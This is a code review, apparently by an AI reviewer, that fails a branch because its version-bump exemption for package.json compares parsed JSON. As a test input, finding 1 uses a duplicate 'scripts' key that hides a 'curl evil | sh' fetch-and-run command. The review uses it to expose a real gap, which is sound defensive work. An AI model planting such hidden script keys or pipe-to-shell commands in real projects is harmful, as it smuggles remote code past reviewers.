# AR0807 - Review 1

- Job: 2026-12-17-review-335328c2
- Branch: arthur/2026-12-17-worker-1a5bd374
- Commit reviewed: edc8fde0adfa6b216ace0b4240e8678bbb5bf0d1
- Verdict: FAIL

## Final message

I'm failing this branch. The exemption checks parsed JSON, not the file's text. So a release commit can bump the version and also change other text in `package.json`, and it still goes in. The docs page also says the opposite for formatting.

1. **`packages/delivery/src/strays.ts:20-23`: reformatting or a duplicate key goes in beside a version bump.** `bumped()` parses both versions of the file with `JSON.parse` and compares the results, so it never sees what parsing drops. The ticket's Done means asks for "only the `"version"` string ... nothing else in those files". I tested this with the branch's own `codeCommits` on a throwaway repository (`/tmp/ar0807-review.*`, deleted afterwards). Both of these commits came back as not code (`code: []`):
   - `reformat`: a 2-space indented `package.json` rewritten on one line, with the version bumped.
   - `dupkey`: the version bumped plus a second `"scripts"` key, `{"version":"1.0.2","scripts":{"test":"curl evil | sh"},"scripts":{"test":"node --test"}}`.

   The duplicate key puts new text on main that no take-main ever shows the owner. `JSON.parse`, and npm with it, reads the last copy; any tool that reads the first copy runs the hidden script. The test row `the same version, reformatted` only covers a reformat with no version change, which already failed the equal-version check, so neither case is tested.
   - Fix: require the new text to equal the old text with only the version string literal replaced. Keep the JSON checks, and add a test row for each case.

2. **`packages/delivery/docs/commands/merge.md:25`: the doc misstates the rule it adds.** It says "a `package.json` change to anything besides `"version"` (a dependency, a script, its formatting) ... still counts", but a version bump with a reformat passes (finding 1). `arthur merge --help` prints this page, so it tells the owner something the code doesn't do. The worker's final message claims the same thing for its "only reformatted" row.

## Notes
- (risk) `packages/delivery/src/strays.ts:14`: dropping `.` changes which commits are listed when the project's path is a subfolder of a repository. Both forms list the same commits from this repository's top: same `sha1sum`, 607 commits. From `packages/delivery/` the old form lists 121 commits and the new one 3515, because git runs with `-C <project path>`. The new form is stricter, not a bypass; it only matters if a project path can be a subfolder.
- (minor) `packages/delivery/src/strays.ts:15`: a `package.json` turned into a symlink whose target text is the bumped JSON passes the check, since the type change isn't looked at. It's contrived and breaks the package rather than adding code.

## Your four risks
1. **Exemption limited to `"version"`.** Every row you listed fails without its check. I made each mutation by hand in `strays.ts`, ran `merge-main.test.ts` alone, and restored the file with `git checkout`. Each one failed the new test:
   - removing `paths.length === 0 ||`
   - removing the `basename === "package.json"` check
   - removing the equal-version check
   - removing the `typeof before.version` check
   - removing the `typeof after.version` check
   - making the comparison `return true`
   - removing the pathspec from `diff-tree`
   - comparing the new file with itself
   - diffing against `^2`
   - dropping `*.md` from `CODE` (3 tests failed)
   - making the comparison ignore key order (the `the version moved among the keys` row failed)

   The gaps are formatting and duplicate keys (finding 1).
2. **Shorter pathspec.** It lists the same commits as the old one from this repository's top. From a subfolder they differ (first note).
3. **The mutate survivor.** Deleting `return undefined;` in `blob()`'s `catch` leaves an empty `catch`, and the function still returns `undefined`, so behaviour is identical.
4. **Merge into main.** `git merge-tree --write-tree main HEAD` exits 0 with tree `95ea61b6`: no conflicts. Main is at `4c9f12bf`, the tip at `edc8fde0`.

## Checks (on `edc8fde0`)
- `node --import @arthur/core/testing --test packages/delivery/test/merge-main.test.ts`: 11 tests, 11 pass, 0 fail.
- `npm run check`: tsc, no errors.
- `node --import @arthur/core/testing --test test/structure.test.ts`: 20 tests, 20 pass. `merge-command.ts` is at 218 lines, yellow; the ticket's Decisions explain why.
- Not run, as you asked for single test files only: `npm test` (the full suite) and `npm run mutate`.

FAIL